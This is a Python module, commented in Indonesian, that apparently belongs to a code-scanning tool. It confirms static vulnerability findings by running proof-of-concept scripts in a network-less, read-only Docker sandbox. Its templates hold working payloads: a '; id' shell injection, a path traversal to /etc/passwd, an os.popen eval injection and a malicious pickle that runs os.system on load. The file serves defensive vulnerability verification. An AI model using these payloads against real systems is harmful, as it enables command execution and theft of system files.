# -*- coding: utf-8 -*-
"""
PoC sandbox buat SCAN KODE STATIS (beda dari sandbox_runner.py).

Beda penting:
- sandbox_runner.py: buat kode yg MODEL tulis saat scan web. subprocess/os.system DIBLOK
  (model nggak boleh jalanin OS). Tetap terkunci, JANGAN diubah.
- poc_sandbox.py (INI): buat BUKTIIN temuan kode statis lewat EKSEKUSI NYATA. Kode rentan
  + input jahat dijalanin BENERAN biar keluar artefak (uid=, file bocor, dll). Karena butuh
  jalanin OS, dikurung di DOCKER container sekali-pakai yg terisolasi KERAS:
    --network none     : no jaringan (nggak bisa bocor keluar / nyerang luar)
    --read-only        : FS read-only (nggak bisa rusak host)
    --tmpfs /tmp       : cuma /tmp yg writable (ephemeral, hilang pas container mati)
    --user 65534       : nobody (hak minimal)
    --memory/--cpus    : batas resource
    --rm               : auto-hapus
    --pids-limit       : batas proses (anti fork-bomb)
  Defense-in-depth: walau PoC cmdi JALANIN perintah, dia cuma kena container nobody no-net.

KEAMANAN: cuma dipakai buat kode di LAB/REPO SENDIRI (bukan repo luar untrusted tanpa izin).
Artefak nyata dari eksekusi = verdict sah (by-evidence). Teks doang = DITOLAK.
"""
import subprocess, tempfile, os, json

IMAGE = "python:3.11-slim"
WALL_TIMEOUT = 20          # detik (docker + eksekusi)
MEM = "256m"
CPUS = "1"
PIDS = "64"


def run_poc(poc_code, timeout=WALL_TIMEOUT):
    """Jalanin poc_code (Python) di container terisolasi keras. Return dict:
       {stdout, stderr, rc, timeout, error}. Eksekusi OS DIIZINKAN (kurungan = container)."""
    tmp = tempfile.NamedTemporaryFile("w", suffix=".py", delete=False, encoding="utf-8")
    try:
        tmp.write(poc_code)
        tmp.close()
        os.chmod(tmp.name, 0o644)   # biar user nobody (65534) di container bisa baca
        cmd = [
            "docker", "run", "--rm",
            "--network", "none",
            "--read-only",
            "--tmpfs", "/tmp:rw,size=16m",
            "--memory", MEM, "--cpus", CPUS,
            "--pids-limit", PIDS,
            "--user", "65534:65534",
            "-v", "%s:/poc.py:ro" % tmp.name,
            IMAGE, "python", "/poc.py",
        ]
        try:
            p = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout + 8)
            return {"stdout": p.stdout[:6000], "stderr": p.stderr[:2000],
                    "rc": p.returncode, "timeout": False, "error": None}
        except subprocess.TimeoutExpired:
            # bersihin container yg mungkin masih jalan
            return {"stdout": "", "stderr": "", "rc": -1, "timeout": True,
                    "error": "docker PoC timeout"}
        except FileNotFoundError:
            return {"stdout": "", "stderr": "", "rc": -1, "timeout": False,
                    "error": "docker tidak tersedia"}
    finally:
        try:
            os.unlink(tmp.name)
        except Exception:
            pass


# ---- template PoC per kelas: bungkus kode rentan + suntik input jahat, cetak artefak ----
# Tiap template dpt (vuln_src, payload) -> hasilin skrip Python lengkap buat dijalanin di container.

def build_cmdi_poc(vuln_src, func_name, payload="; id"):
    """cmdi: panggil fungsi rentan dgn payload shell. Artefak = output perintah OS (uid=)."""
    return (
        "# --- kode rentan (dari target) ---\n"
        + vuln_src.rstrip() + "\n"
        "# --- PoC: panggil fungsi rentan dgn input jahat ---\n"
        "try:\n"
        "    _r = %s(%r)\n"
        "    print('POC_RETURN:', str(_r)[:300])\n"
        "except Exception as _e:\n"
        "    print('POC_EXC:', type(_e).__name__, _e)\n"
    ) % (func_name, payload)


def build_pathtrav_poc(vuln_src, func_name, payload="../../../../etc/passwd"):
    """path-traversal: panggil fungsi baca-file dgn path keluar. Artefak = isi /etc/passwd."""
    return (
        vuln_src.rstrip() + "\n"
        "try:\n"
        "    _r = %s(%r)\n"
        "    print('POC_FILE_CONTENT:', str(_r)[:400])\n"
        "except Exception as _e:\n"
        "    print('POC_EXC:', type(_e).__name__, _e)\n"
    ) % (func_name, payload)


def build_eval_poc(vuln_src, func_name, payload="__import__('os').popen('id').read()"):
    """code-injection/eval: suntik ekspresi. Artefak = output perintah via eval."""
    return (
        vuln_src.rstrip() + "\n"
        "try:\n"
        "    _r = %s(%r)\n"
        "    print('POC_EVAL_OUT:', str(_r)[:300])\n"
        "except Exception as _e:\n"
        "    print('POC_EXC:', type(_e).__name__, _e)\n"
    ) % (func_name, payload)


def build_deser_poc(vuln_src, func_name, payload="__PICKLE_ID__"):
    """insecure-deserialization: kirim pickle JAHAT yg saat di-loads micu os.system('id').
    Payload PEMBUKTIAN ditentukan HARNESS (non-destruktif: cuma 'id'), BUKAN dari LLM.
    Artefak = uid= (perintah jalan saat unpickle). Diverifikasi sbg kelas cmdi."""
    return (
        vuln_src.rstrip() + "\n"
        "import pickle, os\n"
        "class _E:\n"
        "    def __reduce__(self):\n"
        "        return (os.system, ('id',))\n"
        "_mal = pickle.dumps(_E())\n"
        "try:\n"
        "    _r = %s(_mal)\n"
        "    print('POC_DESER_OUT:', str(_r)[:200])\n"
        "except Exception as _e:\n"
        "    print('POC_EXC:', type(_e).__name__, _e)\n"
    ) % func_name


# ---- verifikasi artefak (anti-FP KETAT, sama filosofi _custom_exploit_evidence web) ----
import re

def verify_artefact(vuln_class, result):
    """Cek stdout PoC punya artefak NYATA sesuai kelas. Return (confirmed:bool, artefact:str)."""
    out = (result or {}).get("stdout", "") or ""
    if vuln_class in ("cmdi", "eval", "code-injection"):
        m = re.search(r"uid=\d+\([^)]+\)", out)      # output perintah `id` beneran jalan
        if m:
            return True, m.group(0)
    if vuln_class == "path-traversal":
        if "root:" in out and ":0:0:" in out:         # isi /etc/passwd beneran kebaca
            m = re.search(r"root:[^\n]*:0:0:[^\n]*", out)
            return True, (m.group(0) if m else "/etc/passwd leaked")
    return False, ""
